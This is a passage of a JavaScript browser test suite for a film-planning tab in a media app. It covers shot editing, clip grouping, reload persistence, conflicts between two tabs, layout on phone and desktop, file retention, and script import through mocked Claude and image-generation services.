    // the film is closed when the picture comes
    await make(1);
    p.kie.finish = false;
    await p.click('#go');
    await p.until('loadJobs().some(j => j.taskIds.length)', 'the frame at Kie');
    p.asked.length = 0;
    await make(1);
    same([p.asked.length, p.asked[0]?.includes('paid again')], [1, true], 'the question about a frame that is being made');
    const id = await p.js('filmState.film.id'), had = (await frames())[0][0];
    await p.js(`filmOpen('')`);
    p.kie.finish = true;
    await p.until('!imageRunning && state.hist[0].filmPicDone', 'the picture to be placed', 20000);
    await p.js(`filmOpen('${id}').then(filmRender)`);
    await p.until(`filmState.episode?.scenes[0].shots[0].startFrame.blobId !== '${had}'`, 'the frame in the film that was closed');

    // the shot is deleted while Kie makes its picture
    await make(3);
    p.kie.finish = false;
    await p.click('#go');
    await p.until('loadJobs().some(j => j.taskIds.length)', 'the last frame at Kie');
    await p.js('filmState.episode.scenes[0].shots.splice(2, 1); filmTouch(filmState.episode)');
    p.kie.finish = true;
    await p.until(`testToasts.some(t => t.includes('The shot of a new picture is not in the film any more'))`, 'the word about the shot that is gone', 20000);

    // on a phone
    await openFilmTab(p);
    await p.size(412, 915, true);
    await openFrames();
    assert(await p.js('document.documentElement.scrollWidth') <= 412, 'the list of frames is wider than a phone');
    await make(1);
    assert(await p.js('document.documentElement.scrollWidth') <= 412, 'the line at the composer is wider than a phone');
    await p.shot('phone-film-frame');
  },

  // a film made by hand is there again, one episode does not write another, and two tabs do not overwrite each other
  async 'film-edit'(p) {
    await p.type('prompt', 'must not be sent');
    await smallFilm(p);
    const levels = [4, 5, 8, 6, 8, 9, 7, 10, 10];
    for (const [i, tension] of levels.entries()) {
      await press(p, '.film-scene-body', '+ Shot');
      await field(p, card(i + 1), 'What happens', `Shot ${i + 1}: அவள் பார்க்கிறாள்`);
      await field(p, card(i + 1), 'Seconds', '1.5');
      await field(p, card(i + 1), 'Tension', tension);
    }
    await field(p, card(1), 'Job', '? Opens');
    await field(p, card(1), 'What the viewer asks', 'Who calls?');
    await press(p, card(1), 'Meena');
    await press(p, card(1), 'Phone');
    await press(p, card(1), 'Use “Wide, night, one lamp”');
    await press(p, card(1), '+ Line');
    await field(p, card(1) + ' .film-line', 'Line', 'அம்மா? நீ எங்க இருக்க?');
    await p.until(`document.querySelectorAll('.film-map .film-piece').length === 9`, 'nine pieces on the map');
    await p.until(`!!document.querySelector('.film-wears select')`, 'the choice of an outfit');
    await field(p, '.film-wears', 'Meena wears', 'Wedding');
    const shot = await p.js('filmState.episode.scenes[0].shots[0]');
    same([shot.job, shot.castIds.length, shot.propIds.length, !!shot.viewId, shot.dialogue[0].castId === shot.castIds[0], await p.js('filmMap(filmState.episode).pieces.map(x => x.tension)'), await p.js('filmState.sums.get(filmState.episode.id).seconds')],
      ['question', 1, 1, true, true, levels, 13.5], 'the first shot, the map, the length');
    assert(await p.js(`!document.querySelector('${card(1)} .film-hints').textContent.includes('No question')`), 'a hint that is solved is still there');
    same(await p.js(`document.querySelector('${card(9)} .film-hints').textContent.includes('no job')`), true, 'the hint of a shot without a job');

    // clips: join, move out, and the last shot joins with nothing
    await p.click(card(1) + ' .film-join input');
    await p.click(card(2) + ' .film-join input');
    const clips = () => p.js(`filmGroups(filmState.episode.scenes[0]).map(g => g.length).join(' ')`);
    same([await clips(), await p.js(`document.querySelector('${card(1)} .film-clip').textContent`)], ['3 1 1 1 1 1 1', 'One clip: 3 shots, 4.5 s'], 'the clips');
    await press(p, card(3), 'Move the shot down');
    same([await clips(), await p.js(`[...document.querySelectorAll('.film-shot')].map(x => x.querySelector('textarea').value.slice(5, 6)).join('')`), await p.js(`document.activeElement.getAttribute('aria-label')`)],
      ['2 1 1 1 1 1 1 1', '124356789', 'Move the shot down'], 'the clips and the order after moving a shot, and the focus');
    await press(p, card(4), 'Move the shot up');
    await press(p, '.film-group', 'Group this scene');
    same(await clips(), '9', 'the scene in clips of 15 s');
    same(await p.js(`document.querySelector('${card(9)} .film-join input').disabled`), true, 'joining the last shot');
    await press(p, '.film-group', 'Ungroup');
    await field(p, card(1), 'Seconds', '40');
    for (const n of [1, 2, 3]) await p.click(card(n) + ' .film-join input');   // 41.5, 43, 44.5
    await p.until(`testToasts.some(t => t.includes('One clip can hold 44 s'))`, 'the reason why these do not fit');
    same(await clips(), '3 1 1 1 1 1 1', 'the clips after one that is too long');
  },

  // reload, episodes, tabs
  async 'film-reload'(p) {
    await smallFilm(p);
    await press(p, '.film-scene-body', '+ Shot');
    await field(p, card(1), 'What happens', 'She looks at the phone');
    await filmSaved(p);
    const now = 'JSON.stringify([filmState.film, filmState.episode])', before = await p.js(now);
    await p.reload();
    await p.until('filmReady', 'the films to be read');
    same(await p.js(now), before, 'the film after a reload');
    same(await p.js(`[$('filmWorkspace').hidden, $('filmPicker').selectedOptions[0].text, document.querySelectorAll('.film-shot').length, state.chars.map(c => c.name)]`), [false, 'Missed call', 1, ['Meena']], 'the tab after a reload');
    // the last words, typed right before the page goes: before the timer that saves them
    await p.js(`(() => {
      const box = document.querySelector('${card(1)} textarea');
      box.value = 'She looks at the phone, and lets it ring';
      box.dispatchEvent(new Event('input', { bubbles: true }));
      clearTimeout(filmTimer);
    })()`);
    await p.reload();
    await p.until('filmReady', 'the films to be read');
    same(await p.js(`[filmState.episode.scenes[0].shots[0].action, filmState.film.cast.length]`), ['She looks at the phone, and lets it ring', 1], 'the last words before a reload');
    same(await stored(p, 'unsaved'), [], 'left over records');

    // a second episode uses the same people; writing in one leaves the other alone
    await p.js('document.querySelector(".film-setup").open = true');
    await field(p, '.film-setup', 'What it is', 'Several');
    await p.until(`!!document.querySelector('.film-back')`, 'the episode of the series');
    await field(p, '.film-episode', 'Title', 'Part 1');
    await press(p, '.film-episode', '← All episodes');
    await p.until(`!!document.querySelector('.film-episodes')`, 'the list of episodes');
    await press(p, '.film-row', 'Copy');
    await p.until(`document.querySelectorAll('.film-row').length === 2`, 'the copied episode');
    await press(p, '.film-row:nth-child(2)', 'Open');
    await p.until(`filmState.episode?.title === 'Part 1 (copy)' && !!document.querySelector('.film-back')`, 'the second episode');
    await filmSaved(p);
    const revs = async () => [(await stored(p, 'films'))[0].rev, ...(await p.js('Promise.all(filmState.film.episodeIds.map(id => filmGet("episodes", id)))')).map(e => e.rev)];
    const [film, first, second] = await revs();
    await p.click('.film-scene-line');
    await field(p, card(1), 'What happens', 'She switches it off');
    await filmSaved(p);
    same(await revs(), [film, first, second + 1], 'what was written after a change in the second episode');
    same(await p.js('filmGet("episodes", filmState.film.episodeIds[0]).then(e => e.scenes[0].shots[0].action)'), 'She looks at the phone, and lets it ring', 'the first episode');

    // another tab writes the same episode
    const other = await p.secondTab();
    await other.until('filmReady && !!filmState.episode', 'the film in the other tab');
    await other.js(`filmState.episode.scenes[0].title = 'From the other tab'; filmTouch(filmState.episode); filmSave()`);
    await field(p, '.film-scene-body', 'Title', 'From this tab');
    await p.until(`testToasts.some(t => t.includes('changed in another tab')) && filmState.episode.scenes[0].title === 'From the other tab'`, 'the newer version and the message');
    await field(p, '.film-scene-body', 'Title', 'Now from here');
    await filmSaved(p);
    await other.js(`filmLookForOthers()`);
    await other.until(`filmState.episode.scenes[0].title === 'Now from here'`, 'the other tab to follow');
    await other.close();

    // deleting an episode, then the film
    await press(p, '.film-episode', '← All episodes');
    await p.until(`!!document.querySelector('.film-episodes')`, 'the list of episodes');
    await press(p, '.film-row:nth-child(2)', 'Delete');
    await p.until(`document.querySelectorAll('.film-row').length === 1`, 'the episode to go');
    same([(await stored(p, 'episodes')).length, (await stored(p, 'files')).length], [1, 2], 'episodes and lists of files');
    await p.click('#filmDeleteBtn');
    await p.until(`!!document.querySelector('.film-empty')`, 'the empty tab');
    same([(await stored(p, 'films')).length, (await stored(p, 'episodes')).length, (await stored(p, 'files')).length, (await p.js(`dbGetAll('blobs')`)).length, await p.js('state.chars.length')], [0, 0, 0, 0, 1], 'films, episodes, lists, files, saved characters');
  },

  // the tab with a full scene and library, on a computer and a phone, dark and light
  async 'film-screens'(p) {
    await smallFilm(p, 'The missed call that nobody in the house wanted to talk about');
    await p.js(`(() => {
      const film = filmState.film, scene = filmState.episode.scenes[0], [meena] = film.cast;
      film.logline = 'A girl finds out who has been calling her mother every night at ten.';
      const jobs = ['question', '', 'clue', 'danger', 'reveal', 'reaction', 'breather', 'question', 'reveal'];
      scene.shots = [5, 4, 6, 7, 9, 6, 3, 7, 10].map((tension, i) => ({ ...filmNewShot(), seconds: [4, 3, 5, 2, 6, 3, 8, 4, 5][i], action: 'Shot ' + (i + 1) + ': மீனா மேசை மேல இருக்குற போன பார்க்கிறா. She does not pick it up, and looks at the door.',
        job: jobs[i], tension, castIds: i === 3 ? [] : [meena.id], placeId: scene.placeId, viewId: i % 2 ? film.places[0].views[0].id : '', joinNext: i > 3 && i < 6, viewer: i % 3 ? 'Who is calling?' : '',
        dialogue: i === 1 || i === 4 ? [{ ...filmNewLine(), castId: i === 1 ? meena.id : '', line: 'அம்மா? நீ எங்க இருக்க?' }] : [] }));
      scene.outfitOf = { [meena.id]: meena.outfits[1].id };
      filmState.episode.scenes.push({ ...filmNewScene(), title: 'Averyveryverylongtitlewithoutanyspace'.repeat(4), shots: [{ ...filmNewShot(), action: 'One more', seconds: 12 }] });
      film.places[0].look = 'Averyveryverylongwordwithoutanyspace'.repeat(5);
      filmTouch(film); filmTouch(filmState.episode); filmRender();
    })()`);
    const outside = `[...document.querySelectorAll('#filmWorkspace *, .topbar *')].filter(el => el.getClientRects().length && !el.closest('.film-map') && (el.getBoundingClientRect().right > innerWidth + 0.5 || el.getBoundingClientRect().left < -0.5)).map(el => el.tagName + '.' + el.className + '#' + el.id).slice(0, 5)`;
    for (const [size, w, h, mobile] of [['computer', 1366, 860, false], ['phone', 412, 915, true]]) {
      await p.size(w, h, mobile);
      for (const theme of ['dark', 'light']) {
        await p.js(`applyTheme('${theme}')`);
        for (const [tab, places] of [['Scenes and shots', ['#filmWorkspace', '.film-map', '.film-shot:nth-child(1)', '.film-shot:nth-child(5)', '.film-scene:nth-child(2)']], ['Library: people, places, things', ['.film-shelf:nth-child(1)', '.film-shelf:nth-child(2)', '.film-shelf:nth-child(3)']]]) {
          await press(p, '.film-tabs', tab);
          for (const [i, place] of places.entries()) {
            assert(await p.js(`!!document.querySelector('${place}')`), place + ' is not on the page');
            await p.js(`document.querySelector('${place}').scrollIntoView({ block: 'start' })`);
            if (SHOTS) await sleep(150);
            await p.shot(`film-${size}-${theme}-${tab.slice(0, 5)}${i}`);
          }
          same(await p.js(outside), [], `parts of ${tab} that stick out on the ${size}`);
        }
      }
    }

    // the same with Claude at work: what it found, the story check, the line with Stop, and lines with other words beside them
    await press(p, '.film-tabs', 'Scenes and shots');
    await p.js(`(() => {
      const { film, episode } = filmState, long = 'Averyveryverylongwordwithoutanyspace'.repeat(4);
      state.chars.push({ id: 'char_r', name: 'Ravi', desc: '', refs: [], createdAt: 1 });
      film.claudeCost = 1.234;
      episode.script.text = ${JSON.stringify(SCRIPT)};
      episode.outline = filmOutline(filmLines(episode.script.text), ${JSON.stringify(FOUND)});
      episode.outline.cast[1].desc = long;
      filmOutlineAdd(episode.outline, ${JSON.stringify(sceneFacts(...range(1, 15)))});
      episode.advice = { id: 'a', problems: [
        { id: '1', role: 'editor', sceneId: episode.scenes[0].id, shotId: episode.scenes[0].shots[2].id, problem: 'Two shots do the same job here, and the viewer waits. ' + long, suggestion: 'Drop this shot and give its look to the one before.', on: true },
        { id: '2', role: 'composer', sceneId: episode.scenes[0].id, shotId: '', problem: 'Music all the way takes the fear away.', suggestion: 'Nothing but the lamp until she picks it up.', on: false }] };
      const shot = episode.scenes[0].shots[1];
      shot.extra = true;
      Object.assign(shot.dialogue[0], { original: 'Amma? Nee enga irukka?', suggestion: 'அம்மா, நீ எங்க இருக்க? சொல்லு.', lang: 'English' });
      filmWork.split = { episodeId: episode.id, parts: [{ title: long, text: 'One' }, { title: 'Two', text: 'Two' }] };
      filmWork.undo = { episodeId: episode.id, text: 'Shots of 12 scenes written.' };
      filmRender();
      document.querySelector('.film-script').open = true;
    })()`);
    const work = `{ filmId: '', episodeId: '', text: 'Shots of scene 4, The phone rings', done: 3, of: 16, got: '"seconds":4', since: Date.now() - 72000, until: 0, cost: 0, stop: new AbortController() }`;
    for (const [size, w, h, mobile] of [['computer', 1366, 860, false], ['phone', 412, 915, true]]) {
      await p.size(w, h, mobile);
      for (const [theme, run] of [['dark', work], ['light', 'null']]) {
        await p.js(`applyTheme('${theme}'); filmWork.run = ${run}; filmPaint()`);
        for (const [i, place] of ['#filmWorkspace', '.film-script-tools', '.film-outline', '.film-outline > details:nth-of-type(4)', '.film-advice', '.film-line'].entries()) {
          assert(await p.js(`!!document.querySelector('${place}')`), place + ' is not on the page');
          await p.js(`document.querySelector('${place}').scrollIntoView({ block: '${i ? 'center' : 'start'}' })`);
          if (SHOTS) await sleep(150);
          await p.shot(`film-${size}-${theme}-claude${i}`);
        }
        same(await p.js(outside), [], `parts of Claude that stick out on the ${size}`);
        if (run !== 'null') same(await p.js(`(() => { const r = $('filmStopBtn').getBoundingClientRect(); return !!document.elementFromPoint(r.x + 5, r.y + 5)?.closest('#filmStopBtn'); })()`), true, 'Stop stays in sight on the ' + size);
      }
    }
  },

  // an episode of 45 minutes: 60 scenes, 800 shots
  async 'film-large'(p) {
    await smallFilm(p, 'Long');
    const times = await p.js(`(async () => {
      const { film, episode } = filmState, jobs = ['question', 'clue', 'danger', 'reveal', 'reaction', 'breather'];
      let n = 0;
      episode.scenes = Array.from({ length: 60 }, (_, s) => ({ ...filmNewScene('Scene ' + (s + 1)), placeId: film.places[0].id, shots: Array.from({ length: s < 20 ? 14 : 13 }, () => ({ ...filmNewShot(), seconds: 3.4, job: jobs[n % 6], tension: 3 + n++ % 8, action: 'She looks at the phone. '.repeat(6), viewer: 'Who is calling?', castIds: [film.cast[0].id] })) }));
      filmView.scene = episode.scenes[3].id;
      filmTouch(episode);
      const out = {}, time = async (name, run) => { const at = performance.now(); await run(); document.body.offsetHeight; out[name] = Math.round(performance.now() - at); };
      await time('draw', filmRender);
      await time('paint', filmPaint);
      await time('save', filmSave);
      out.scenes = document.querySelectorAll('.film-scene').length; out.cards = document.querySelectorAll('.film-shot').length;
      return out;
    })()`);
    same([times.scenes, times.cards], [60, 14], 'scenes and shot cards');
    assert(times.draw < 1500 && times.paint < 250 && times.save < 1500, 'too slow: ' + JSON.stringify(times));
    if (SHOTS) console.log('     film-large, milliseconds: ' + JSON.stringify(times));
    await p.js(`document.querySelector('.film-map').scrollIntoView({ block: 'center' })`);
    await p.shot('film-large-map');
    // from the map of scenes into the shots of a scene, and back
    assert(await p.js(`document.querySelectorAll('.film-piece').length === 60`), 'the map shows ' + await p.js(`document.querySelectorAll('.film-piece').length`) + ' pieces');
    await p.reload();
    await p.until('filmReady && filmState.episode', 'the films to be read');
    same(await p.js(`[filmSum(filmState.episode).shots, filmClock(filmSum(filmState.episode).seconds)]`), [800, '45:20'], 'the film after a reload');
  },

  // files of a film outlive the gallery entry they came from, and "clear cached videos"
  async 'film-keep'(p) {
    await p.type('prompt', 'A dark room');
    await p.click('#go');
    await p.until('state.hist.length === 1', 'the picture');
    await p.click('.studio-btn[data-studio="video"]');
    await p.type('vidPrompt', 'The lamp flickers');
    await p.click('#vidGo');
    await p.until('vidState.hist.length === 1', 'the video');
    await smallFilm(p);
    await p.js(`document.activeElement.blur()`);
    p.kie.created.length = 0;
    await p.send('Input.dispatchKeyEvent', { type: 'keyDown', key: 'Enter', code: 'Enter', windowsVirtualKeyCode: 13, modifiers: 2 });
    await sleep(200);
    same(p.kie.created.length, 0, 'paid tasks after Ctrl+Enter in the Film tab');
    await press(p, '.film-tabs', 'Library: people, places, things');
    await press(p, '.film-shelf:nth-child(2) .film-sub', 'From Studio');
    await p.click('#assetPickerGrid .asset-tile');
    await p.until('filmState.film.places[0].views[0].refs.length === 1', 'the picture in the view');
    // a clip in an episode that is not open
    await p.js(`(async () => {
      const episode = filmNewEpisode(filmState.film.id, 'Later');
      episode.scenes = [{ ...filmNewScene(), takes: [{ id: 't', files: [{ blobId: vidState.hist[0].outputs[0].blobId }] }] }];
      filmState.film.kind = 'series';
      filmState.film.episodeIds.push(episode.id);
      filmState.dirty.add(filmState.film).add(episode);
      await filmSave();
    })()`);
    const [picture, clip] = await p.js('[state.hist[0].outputs[0].blobId, vidState.hist[0].outputs[0].blobId]');
    const there = id => p.js(`dbGet('blobs', '${id}').then(r => !!r?.blob)`);
    await p.reload();
    await p.until('filmReady && state.hist.length === 1', 'the app after a reload');
    await p.js(`clearCachedVideoBlobs()`);
    assert(await p.js(`testToasts.some(t => t.includes('1 file(s) stay, because a film uses them'))`), 'no word about the clip that stays');
    await p.js(`removeHistoryEntries('image', [...state.hist])`);
    await p.js(`removeHistoryEntries('video', [...vidState.hist])`);
    same([await p.js('state.hist.length + vidState.hist.length'), await there(picture), await there(clip)], [0, true, true], 'history, picture of the view, clip of the other episode');
    // without the list of films nothing is deleted
    await p.js(`(async () => {
      const blobId = await saveBlob(new Blob(['x'], { type: 'image/png' }), 'image');
      await dbPut('history', { id: 'hist_x', createdAt: 1, outputs: [{ blobId }], modelName: 'x', prompt: '' });
      await reloadDataFromDB();
      window.lost = blobId;
      const db = filmState.db;
      filmState.db = null;
      await removeHistoryEntries('image', [...state.hist]);
      filmState.db = db;
    })()`);
    same([await there(await p.js('lost')), await p.js(`testToasts.some(t => t.includes('could not be read'))`)], [true, true], 'a file while the films cannot be read');
    // the film gone, its files go too
    await p.click('#filmDeleteBtn');
    await p.until(`!!document.querySelector('.film-empty')`, 'the empty tab');
    same([await there(picture), await there(clip)], [false, false], 'the files after deleting the film');
  },

  // a script becomes people, places, scenes and shots. A broken answer, Stop and a reload keep what is finished.
  async 'film-script'(p) {
    p.expectErrors();
    await p.js(`dbPut('characters', { id: 'char_r', name: 'Ravi', desc: 'another Ravi', refs: [], createdAt: 1 }).then(reloadDataFromDB)`);
    await scriptFilm(p);
    answers(p, FOUND, sceneFacts(...range(1, 15)), { status: 500, message: 'the fake Claude fell over' });
    await press(p, '.film-script', '✨ Read the script');
    await claudeDone(p, 'the first reading');
    assert(await p.js(`testToasts.at(-1).includes('Reading scene 16 to 17: the fake Claude fell over')`), 'the message: ' + await p.js('testToasts.at(-1)'));
    same(await p.js(`[filmState.episode.outline.scenes.length, filmState.episode.outline.scenes.filter(s => s.done).length, filmState.film.cast.length, filmState.episode.scenes.length]`), [17, 15, 0, 0], 'found, with details, in the film');
    await filmSaved(p);
    await p.reload();
    await p.until('filmReady && !!document.querySelector(".film-outline .film-found")', 'what was found, after a reload');
    answers(p, sceneFacts(16, 17));
    await press(p, '.film-outline', '✨ Go on');
    await claudeDone(p, 'the other scenes');
    same(await p.js(`[filmState.episode.outline.scenes.every(s => s.done), [...document.querySelectorAll('.film-outline > details:first-of-type .film-found b')].map(b => b.textContent)]`), [true, ['Meena', 'Ravi']], 'all scenes, and the people');

    // what was sent
    const [read, scenes, , more] = p.kie.claude;
    same([read.model, read.output_config.effort, read.stream, read.max_tokens], ['claude-opus-5-6', 'high', true, 128000], 'the settings of the first call');
    const sent = b => b.messages[0].content.map(c => c.text).join('\n');
    assert(sent(read).includes('3| INT. LIVING ROOM - NIGHT\n4| Meena sits on the sofa.') && !sent(read).includes('\n2|'), 'the script with numbers: ' + sent(read).slice(0, 400));
    assert(sent(scenes).includes('<scene number="15"') && !sent(scenes).includes('<scene number="16"') && sent(scenes).includes('- Living room. What it is like: Small, green walls. Layout: Door'), 'the first 15 scenes and the places');
    assert(sent(more).includes('<scene number="17"') && !sent(more).includes('<scene number="15"') && sent(more).includes('- Street: night, one lamp') && sent(more).includes('Summary 15.'), 'the last two scenes, the lights, and the scene before');
    same(await p.js(`Object.entries({ a: FILM_READ_SCHEMA, b: FILM_SCENES_SCHEMA, c: FILM_SHOTS_SCHEMA, d: FILM_FIX_SCHEMA, e: FILM_CHECK_SCHEMA, f: FILM_SPLIT_SCHEMA, g: FILM_PDF_SCHEMA }).length`), 7, 'schemas');
    for (const name of ['READ', 'SCENES', 'SHOTS', 'FIX', 'CHECK', 'SPLIT', 'PDF']) checkSchema(await p.js(`FILM_${name}_SCHEMA`), name);

    // a saved character has the same name: the user has to say who it is
    await press(p, '.film-outline', 'Use this');
    await p.until(`testToasts.at(-1).includes('saved character named Ravi')`, 'the question about Ravi');
    same(await p.js('[filmState.film.cast.length, document.activeElement.tagName]'), [0, 'SELECT'], 'nothing is taken before the answer');
    await field(p, '.film-outline', 'There is a saved character', 'No, this is another');
    await press(p, '.film-outline', 'Use this');
    const film = () => p.js(`({ title: filmState.film.title, cast: filmState.film.cast.map(m => [m.name, state.chars.find(c => c.id === m.charId)?.name, m.outfits.length, m.sound]), places: filmState.film.places.map(x => x.name), props: filmState.film.props.length,
      scenes: filmState.episode.scenes.length, outline: !!filmState.episode.outline, chars: state.chars.map(c => c.name + ': ' + c.desc).sort() })`);
    const taken = { title: 'Missed call', cast: [['Meena', 'Meena', 2, 'Low and tired.'], ['Ravi', 'Ravi (Untitled film)', 1, '']], places: ['Living room', 'Street'], props: 1, scenes: 17, outline: false,
      chars: ['Meena: 27, long black hair, mustard kurta.', 'Ravi (Untitled film): 30, thin.', 'Ravi: another Ravi'] };
    await p.until('filmState.episode.scenes.length === 17', 'the scenes');
    same(await film(), taken, 'the film after "Use this"');
    same(await p.js(`(() => { const s = filmState.episode.scenes[0], m = filmState.film.cast[0]; return [s.text.split('\\n')[0], s.time, s.turn, filmOutfit(m, s).name, filmOutfit(m, filmState.episode.scenes[1]).name]; })()`), ['INT. LIVING ROOM - NIGHT', 'night', 'Turn 1.', 'Wedding', 'Usual'], 'the first scene');
    await p.click('#filmUndoBtn');
    await p.until(`document.querySelectorAll('.film-outline .film-found').length > 0 && state.chars.length === 1`, 'the list after Undo');
    same(await film(), { title: '', cast: [], places: [], props: 0, scenes: 0, outline: true, chars: ['Ravi: another Ravi'] }, 'the film after Undo');
    same(await p.js(`dbGetAll('characters').then(all => all.length)`), 1, 'characters in the database after Undo');
    await press(p, '.film-outline', 'Use this');
    await p.until('filmState.episode.scenes.length === 17', 'the scenes again');
    same(await film(), taken, 'the film after "Use this" again');

    // the shots of the first scene
    await p.shot('film-claude-scenes');
    answers(p, FIRST_SHOTS);
    await press(p, '.film-next', '✨ Write the shots of scene 1');
    await claudeDone(p, 'the shots of the first scene');
    same(await p.js(`[...document.querySelectorAll('.film-shot')].map(x => [x.querySelector('.film-no').textContent, !!x.querySelector('.film-extra'), [...x.querySelectorAll('.film-line > .film-field textarea')].map(t => t.value).join()])`),
      [['1.1', false, ''], ['1.2', false, 'யாரு இது?'], ['1.3', true, 'நான்தான், அக்கா.']], 'the shots on the screen');
    same(await p.js(`filmState.film.places[0].views.map(v => [v.name, v.side, v.light])`), [['Wide', 'wide', 'night, one lamp'], ['Toward the door', 'right', 'night, one lamp']], 'the views the shots need');
    same(await p.js(`filmHints(filmState.film, filmState.episode).filter(h => ['missing', 'changed'].includes(h.kind)).map(h => h.text)`), [], 'every line is there, word for word');
    const first = p.kie.claude.at(-1);
    same([first.messages[0].content.length, first.messages[0].content[0].cache_control, first.system.includes('- "line" is word for word'), first.system.includes('Nobody speaks in this film')], [2, { type: 'ephemeral' }, true, false], 'the call for the shots');
    assert(sent(first).includes('Meena wears "Wedding"') && sent(first).includes('27, long black hair') && sent(first).includes('Naan dhaan, Akka.') && sent(first).includes('The next scene: street. Summary 2.'), 'what Claude is told about the scene');
    await press(p, card(2) + ' .film-line', 'Use it');
    same(await p.js(`(() => { const d = filmState.episode.scenes[0].shots[1].dialogue[0]; return [d.line, d.original, d.suggestion, document.querySelector('${card(2)} .film-said span:last-child').textContent]; })()`), ['யாருங்க?', 'Yaaru ithu?', '', 'Yaaru ithu?'], 'the suggested line, with the words of the script beside it');
    await p.shot('film-claude-shots');

    // all the others: one answer is broken, then Stop; what is finished stays, also after a reload
    const one = { shots: [madeShot({ cast: ['Meena'], dialogue: [] })] };
    answers(p, one, { blocks: ['{'], stop: 'max_tokens' }, { status: 429, message: 'slow down' }, one, { hold: true });
    await press(p, '.film-next', '✨ Write the shots of the other 16 scenes');
    await p.until('filmWork.run?.done === 3 && !filmWork.run.until', 'scene 5, after one that failed and one that had to wait');
    same(await p.js(`[$('filmStopBtn').offsetWidth > 0, /^Shots of scene 5, room 5 · 3 of 16 done · 0:0\\d · thinking$/.test($('filmWorkText').textContent), $('filmWorkBar').value]`), [true, true, 3], 'the line that says what Claude does: ' + await p.js(`$('filmWorkText').textContent`));
    // writing goes on meanwhile, also in another film
    await field(p, '.film-scene-body', 'Title', 'My own title');
    await p.click('#filmStopBtn');
    await claudeDone(p, 'Claude to stop');
    const shots = `filmState.episode.scenes.map(s => s.shots.length).join('')`;
    same([await p.js(shots), await p.js('testToasts.at(-1)'), await p.js(`document.querySelector('.film-next button').textContent`)], ['31010000000000000', 'Stopped. What was finished is kept.×', '✨ Write the shots of the other 14 scenes'], 'what is there after Stop');
    same(p.kie.claude.slice(-5).map(b => b.messages[0].content[0].text).every((t, i, all) => t === all[0]), true, 'the part for the cache is the same in every call');
    await filmSaved(p);
    await p.reload();
    await p.until('filmReady && !!filmState.episode', 'the film after a reload');
    same([await p.js(shots), await p.js('filmState.episode.scenes[0].title')], ['31010000000000000', 'My own title'], 'the film after a reload');

    // the answers arrive while another film is open
    answers(p, ...Array(14).fill(one));
    await press(p, '.film-next', '✨ Write the shots of the other 14 scenes');
    await p.click('#filmNewBtn');
    await claudeDone(p, 'the other scenes');
    const kept = await p.js(`filmGetAll('films').then(all => all.find(f => f.title === 'Missed call')).then(async f => ({ cost: f.claudeCost, episode: await filmGet('episodes', f.episodeIds[0]) }))`);
    same([await p.js('filmState.film.title'), await p.js('filmState.episode.scenes.length'), kept.episode.scenes.map(s => s.shots.length).join('')], ['', 0, '31111111111111111'], 'the shots are in the film they belong to');
    // 21 answers of 10 tokens in and 10 out with Opus 5.6, also the one that was cut off; a refusal costs nothing
    same(Math.round(kept.cost * 1e6), 21 * 240, 'what Claude cost, in millionths of a dollar');
    same(p.kie.created.length, 0, 'paid tasks on Kie');
  },

  // a script from a file: Word (also as a table), text, PDF; and one script for several episodes
  async 'film-script-files'(p) {
    await scriptFilm(p, 'old words');
    const text = () => p.js('filmState.episode.script.text');
    const open = (name, make) => p.js(`(async () => {
      const input = document.querySelector('.film-script input[type=file]'), files = new DataTransfer();
      files.items.add(${make});
      input.files = files.files;
      input.dispatchEvent(new Event('change'));
    })()`);
    const w = (tag, inside) => `<w:${tag}>${inside}</w:${tag}>`, para = t => w('p', w('pPr', '<w:tabs><w:tab w:val="left"/></w:tabs>') + w('r', w('t', t)));
    const word = body => `new File([buildZipBlob([{ name: '[Content_Types].xml', data: new TextEncoder().encode('<x/>') }, { name: 'word/document.xml', data: new TextEncoder().encode(${JSON.stringify(`<?xml version="1.0"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>${body}</w:body></w:document>`)}) }])], 'script.docx')`;
    await open('docx', word(para('INT. ROOM - NIGHT') + w('p', w('r', w('t', 'Meena &amp; Ravi') + '<w:tab/>' + w('t', 'wait')) + w('del', w('r', w('delText', 'gone')))) + w('p', '') + w('sdt', w('sdtContent', para('மீனா: யாரு அது?')))));
    await p.until(`testToasts.some(t => t.includes('3 lines from “script.docx”'))`, 'the Word file');
    same([await text(), await p.js(`document.querySelector('.film-script textarea').value === filmState.episode.script.text`), p.dialogs], ['INT. ROOM - NIGHT\nMeena & Ravi\twait\n\nமீனா: யாரு அது?', true, ['confirm']], 'the text of the Word file; the user was asked, because words were there');
    const cell = (...paras) => w('tc', paras.map(para).join('')), row = (...cells) => w('tr', cells.join(''));
    await open('docx', word(para('Scene 1') + w('tbl', row(cell('She waits.', 'It rings.'), cell('MEENA', 'Who is it?')) + row(cell('He runs.'), cell('')))));
    await p.until(`testToasts.some(t => t.includes('It has a table'))`, 'the Word file with a table');
    same(await text(), 'Scene 1\nShe waits.\nIt rings.\nMEENA\nWho is it?\n\nHe runs.', 'two columns, row by row, from left to right');
    await open('txt', `new File([new Uint8Array([0xff, 0xfe, ...new Uint8Array(new Uint16Array([...'மீனா'].map(c => c.charCodeAt(0))).buffer)])], 'a.txt')`);
    await p.until(`filmState.episode.script.fileName === 'a.txt'`, 'the text file');
    same(await text(), 'மீனா', 'a text file in UTF-16');
    await open('txt', `new File(['One.\\r\\nTwo.\\r\\n'], 'windows.txt')`);
    await p.until(`filmState.episode.script.fileName === 'windows.txt'`, 'the text file from Windows');
    same([await text(), await p.js(`document.querySelector('.film-script textarea').value === filmState.episode.script.text`)], ['One.\nTwo.', true], 'the line ends of Windows');
    for (const [name, make, message] of [['doc', `new File([new Uint8Array([0xd0, 0xcf, 0x11, 0xe0])], 'old.doc')`, 'Save it as .docx'], ['zip', `new File([buildZipBlob([{ name: 'x.txt', data: new Uint8Array(3) }])], 'x.docx')`, 'this is not a Word file'], ['txt', `new File(['  '], 'empty.txt')`, 'there is no text in it']]) {
      await open(name, make);
      await p.until(`testToasts.some(t => t.includes(${JSON.stringify(message)}))`, 'the message about ' + name);
    }
    same(await text(), 'One.\nTwo.', 'the script after files that cannot be read');

    // a PDF of 20 pages, half of them packed: in two calls, and Stop between them
    const pdf = `new File([await (async () => {
      const packed = new Uint8Array(await new Response(new Blob(['<</Type/Page>>'.repeat(10) + '<</Type /Pages/Count 20>>']).stream().pipeThrough(new CompressionStream('deflate'))).arrayBuffer());
      return new Blob(['%PDF-1.7\\n', '1 0 obj <</Type /Page>> endobj\\n'.repeat(10), '9 0 obj <</Type /ObjStm /Length ' + packed.length + '>>\\nstream\\r\\n', packed, '\\r\\nendstream']);
